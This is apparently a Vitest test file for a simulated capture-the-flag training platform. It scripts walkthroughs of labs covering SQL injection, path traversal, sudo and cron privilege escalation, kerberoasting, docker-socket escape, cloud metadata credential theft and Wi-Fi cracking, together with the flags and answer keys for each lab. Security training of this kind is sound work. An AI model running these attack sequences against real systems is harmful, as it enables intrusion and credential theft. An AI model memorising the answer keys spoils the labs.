import { describe, expect, it } from "vitest";
import { getLab } from "@/data/labs";
import { checkTask, runCommand, type ShellState } from "@/lib/labEngine";

function play(labId: string, cmds: string[]) {
  const lab = getLab(labId)!;
  let state: ShellState = { ctx: lab.startCtx, flags: [] };
  const outs: string[] = [];
  for (const c of cmds) {
    const r = runCommand(lab, state, c);
    state = r.state;
    outs.push(r.out);
  }
  return { outs, state };
}

describe("labs: full walkthroughs", () => {
  it("Lame-Nest: ftp anon -> ssh -> sudo find -> root flag", () => {
    const { outs, state } = play("lame-nest", [
      "nmap -sC -sV 10.10.11.42",
      "ftp 10.10.11.42",
      "anonymous",
      "get notes.txt",
      "bye",
      "cat notes.txt",
      "ssh marko@10.10.11.42",
      "Marko#2019",
      "cat user.txt",
      "sudo -l",
      "sudo find . -exec /bin/sh \\; -quit",
      "cat /root/root.txt",
    ]);
    expect(outs[0]).toContain("21/tcp open  ftp");
    expect(outs[5]).toContain("Marko#2019");
    expect(outs[8]).toBe("GEO{ftp_anon_is_dangerous}");
    expect(outs[9]).toContain("/usr/bin/find");
    expect(state.ctx).toBe("root");
    expect(outs[11]).toBe("GEO{find_exec_gives_root}");
  });

  it("Lame-Nest: wrong ssh password is rejected", () => {
    const { state } = play("lame-nest", ["ssh marko@10.10.11.42", "hunter2"]);
    expect(state.ctx).toBe("local");
  });

  it("Borjomi Shop: SQLi cookie then LFI flag; no cookie = redirect", () => {
    const { outs } = play("borjomi-shop", [
      "curl http://10.10.11.58/admin-panel",
      `curl -X POST http://10.10.11.58/login -d "user=admin' OR 1=1-- -&pass=x"`,
      `curl -b "session=a8f3c1d9" http://10.10.11.58/admin-panel`,
      `curl -b "session=a8f3c1d9" "http://10.10.11.58/admin-panel/export?file=../../../../home/shopadmin/flag.txt"`,
    ]);
    expect(outs[0]).toContain("302");
    expect(outs[1]).toContain("a8f3c1d9");
    expect(outs[2]).toContain("GEO{sqli_opens_the_admin_door}");
    expect(outs[3]).toBe("GEO{path_traversal_reads_everything}");
  });

  it("Mtkvari: bash -p only works after the cron job has run the planted command", () => {
    const early = play("mtkvari", ["bash -p", "cat /root/root.txt"]);
    expect(early.state.ctx).toBe("box");
    const { state, outs } = play("mtkvari", [
      "echo 'chmod u+s /bin/bash' >> /opt/backup.sh",
      "sleep 60",
      "ls -l /bin/bash",
      "bash -p",
      "cat /root/root.txt",
    ]);
    expect(outs[2]).toContain("rws");
    expect(state.ctx).toBe("root");
    expect(outs[4]).toBe("GEO{cron_runs_what_you_can_write}");
  });

  it("Ciphers: decodes base64 and cracks md5 hashes", () => {
    const { outs } = play("shifrebi", [
      "base64 -d secret.b64",
      "john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt",
      "john --show hashes.txt",
      "cat note.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'",
    ]);
    expect(outs[0]).toBe("GEO{base64_is_not_encryption}");
    expect(outs[2]).toContain("nino:tbilisi123");
    expect(outs[3]).toContain("GEO{rot13_is_not_security}");
  });

  it("Logs: top attacker IP and failed-login count", () => {
    const { outs } = play("logs", [
      `grep "Failed password" auth.log | wc -l`,
      `grep "Failed password" auth.log | awk '{print $11}' | sort | uniq -c | sort -rn | head`,
    ]);
    expect(outs[0]).toBe("4821");
    expect(outs[1]).toContain("4790 185.220.101.4");
  });

  it("Phish Hook: header analysis, decoded link, source flag and report", () => {
    const { outs, state } = play("phish-hook", [
      "mail 1",
      "dig TXT qartu-bank.ge",
      "base64 -d payload.b64",
      "curl https://login.qartu-secure.net/reset",
      "curl -I https://login.qartu-secure.net/reset",
      "report security@qartu-bank.ge",
    ]);
    expect(outs[0]).toContain("softfail");
    expect(outs[1]).toContain("p=reject");
    expect(outs[2]).toBe("https://login.qartu-secure.net/reset");
    expect(outs[3]).toContain("GEO{phishing_link_analyzed}");
    expect(outs[4]).toContain("200 OK");
    expect(state.flags).toContain("reported");
  });

  it("API Vault: BOLA then mass assignment unlocks the admin export", () => {
    const { outs, state } = play("api-vault", [
      "curl http://10.10.11.91/openapi.json",
      `curl -H "Authorization: Bearer demo.user.token" http://10.10.11.91/api/users/1002`,
      `curl -X PATCH http://10.10.11.91/api/users/1001 -H "Content-Type: application/json" -d '{"role":"admin"}'`,
      `curl -H "Origin: https://evil.test" http://10.10.11.91/api/users/1001`,
      `curl -H "Authorization: Bearer demo.user.token" http://10.10.11.91/api/admin/export`,
    ]);
    expect(outs[0]).toContain("Vault API");
    expect(outs[1]).toContain("GEO{bola_exposes_everyone}");
    expect(outs[2]).toContain('"role":"admin"');
    expect(outs[3]).toContain("Access-Control-Allow-Credentials: true");
    expect(outs[4]).toContain("GEO{mass_assignment_grants_admin}");
    expect(state.flags).toContain("admin");
  });

  it("AD Outpost: SPN -> kerberoast -> crack -> psexec -> domain flag", () => {
    const early = play("ad-outpost", ["psexec //10.10.12.20 -u svc_backup -p Backup2019! cmd"]);
    expect(early.state.ctx).toBe("local");
    const { outs, state } = play("ad-outpost", [
      "nmap -sC -sV 10.10.12.20",
      "smbclient -L //10.10.12.20",
      "smbclient //10.10.12.20/public -N",
      "cat notes.txt",
      "Get-SPN svc_backup",
      "kerberoast svc_backup",
      "hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt",
      "psexec //10.10.12.20 -u svc_backup -p Backup2019! cmd",
      "type C:\\flag.txt",
    ]);
    expect(outs[0]).toContain("389/tcp open  ldap");
    expect(outs[2]).toContain("notes.txt");
    expect(outs[3]).toContain("svc_backup");
    expect(outs[6]).toContain("Backup2019!");
    expect(state.ctx).toBe("ad_shell");
    expect(outs[8]).toBe("GEO{kerberoast_opens_the_domain}");
  });

  it("Container Escape: docker socket -> host mount -> chroot -> host flag", () => {
    const { outs, state } = play("container-escape", [
      "id",
      "env",
      "ls -la /var/run",
      "curl --unix-socket /var/run/docker.sock http://localhost/containers/json",
      "docker inspect host-mount",
      "mount",
      "chroot /host sh",
      "cat /root/flag.txt",
    ]);
    expect(outs[2]).toContain("docker.sock");
    expect(outs[3]).toContain("host-mount");
    expect(outs[4]).toContain('"Mode": "rw"');
    expect(state.ctx).toBe("host");
    expect(outs[7]).toBe("GEO{never_mount_docker_socket}");
  });

  it("Rustavi AD: SMB -> NTLM hashes -> john -> hashcat -> domain flag", () => {
    const lab = getLab("rustavi-ad")!;
    const answers = [
      "445",
      "public",
      "svc_report",
      "rustavi2026",
      "geo{ntlm_hash_cracked_offline}",
    ];
    const { outs } = play("rustavi-ad", [
      "enum4linux -a 10.10.13.30",
      "smbclient -L //10.10.13.30",
      "smbclient //10.10.13.30/public -N",
      "cat notes.txt",
      "john --wordlist=/usr/share/wordlists/rockyou.txt ntlm.txt",
      "hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt",
    ]);
    expect(outs[0]).toContain("445");
    expect(outs[2]).toContain("ntlm.txt");
    expect(outs[4]).toContain("rustavi2026");
    expect(outs[5]).toContain("GEO{ntlm_hash_cracked_offline}");
    expect(answers).toHaveLength(lab.tasks.length);
    lab.tasks.forEach((task, i) => expect(checkTask(task, answers[i]!)).toBe(true));
  });

  it("Kazbegi Wi-Fi: scan -> handshake capture -> aircrack-ng flag", () => {
    const lab = getLab("kazbegi-wifi")!;
    const answers = [
      "aa:bb:cc:dd:ee:ff",
      "kazbegi-guest",
      "capture.pcap",
      "kazbegi2026",
      "geo{handshake_is_offline_crackable}",
    ];
    const { outs } = play("kazbegi-wifi", [
      "airodump-ng wlan0",
      "airodump-ng --write capture wlan0",
      "aircrack-ng capture.pcap -w wordlist",
    ]);
    expect(outs[0]).toContain("AA:BB:CC:DD:EE:FF");
    expect(outs[1]).toContain("capture.pcap");
    expect(outs[2]).toContain("GEO{handshake_is_offline_crackable}");
    expect(answers).toHaveLength(lab.tasks.length);
    lab.tasks.forEach((task, i) => expect(checkTask(task, answers[i]!)).toBe(true));
  });

  it("Orbi Cloud: bucket -> metadata role -> private bucket flag", () => {
    const lab = getLab("orbi-cloud")!;
    const answers = [
      "orbi-lab-backups",
      "notes.txt",
      "OrbiLabRole",
      "orbi-lab-private",
      "geo{public_bucket_leaks_metadata}",
    ];
    const { outs } = play("orbi-cloud", [
      "aws s3 ls",
      "aws s3 ls s3://orbi-lab-backups",
      "aws s3 cp s3://orbi-lab-backups/notes.txt notes.txt",
      "cat notes.txt",
      "curl http://metadata.orbi-lab.local/latest/meta-data/iam/security-credentials/",
      "curl http://metadata.orbi-lab.local/latest/meta-data/iam/security-credentials/OrbiLabRole",
      "aws s3 ls s3://orbi-lab-private",
      "aws s3 cp s3://orbi-lab-private/flag.txt flag.txt",
      "cat flag.txt",
    ]);
    expect(outs[0]).toContain("orbi-lab-backups");
    expect(outs[4]).toContain("OrbiLabRole");
    expect(outs[5]).toContain("SIMULATED-TOKEN");
    expect(outs[8]).toBe("GEO{public_bucket_leaks_metadata}");
    expect(answers).toHaveLength(lab.tasks.length);
    lab.tasks.forEach((task, i) => expect(checkTask(task, answers[i]!)).toBe(true));
  });

  it("Vake Buffer Overflow: gdb crash -> pattern -> simulated flag", () => {
    const lab = getLab("vake-bof")!;
    const answers = [
      "gdb",
      "0x41414141",
      "72",
      "flag{root_shell_pwned}",
      "geo{overflow_offset_found_simulated}",
    ];
    const { outs } = play("vake-bof", [
      "gdb ./vake_service",
      "run",
      'python -c "print(pattern)"',
      'run $(python -c "print(pattern)")',
    ]);
    expect(outs[1]).toContain("0x41414141");
    expect(outs[2]).toContain("72");
    expect(outs[3]).toContain("flag{root_shell_pwned}");
    expect(outs[3]).toContain("GEO{overflow_offset_found_simulated}");
    expect(answers).toHaveLength(lab.tasks.length);
    lab.tasks.forEach((task, i) => expect(checkTask(task, answers[i]!)).toBe(true));
  });

  it("Metro Incident: PCAP metadata -> C2 IP -> key -> HTTP flag", () => {
    const lab = getLab("metro-incident")!;
    const answers = [
      "1842",
      "tcp",
      "203.0.113.44",
      "metro-decrypt-2026",
      "geo{pcap_reveals_c2_and_key}",
    ];
    const { outs } = play("metro-incident", [
      "capinfos metro-incident.pcap",
      "tshark -r metro-incident.pcap -q -z io,phs",
      'tshark -r metro-incident.pcap -Y "ip.addr == 203.0.113.44"',
      "strings metro-incident.pcap | grep -i key",
      'tshark -r metro-incident.pcap -Y "http" -T fields -e text',
    ]);
    expect(outs[0]).toContain("1842");
    expect(outs[2]).toContain("203.0.113.44");
    expect(outs[3]).toContain("metro-decrypt-2026");
    expect(outs[4]).toContain("GEO{pcap_reveals_c2_and_key}");
    expect(answers).toHaveLength(lab.tasks.length);
    lab.tasks.forEach((task, i) => expect(checkTask(task, answers[i]!)).toBe(true));
  });
});

describe("lab answers", () => {
  it("accept flags case-insensitively and reject wrong ones", () => {
    const task = getLab("lame-nest")!.tasks.find((t) => t.id === "user")!;
    expect(checkTask(task, "geo{FTP_anon_is_dangerous}")).toBe(true);
    expect(checkTask(task, "GEO{nope}")).toBe(false);
    const ports = getLab("lame-nest")!.tasks.find((t) => t.id === "ports")!;
    expect(checkTask(ports, "21, 22, 80")).toBe(true);
  });
});
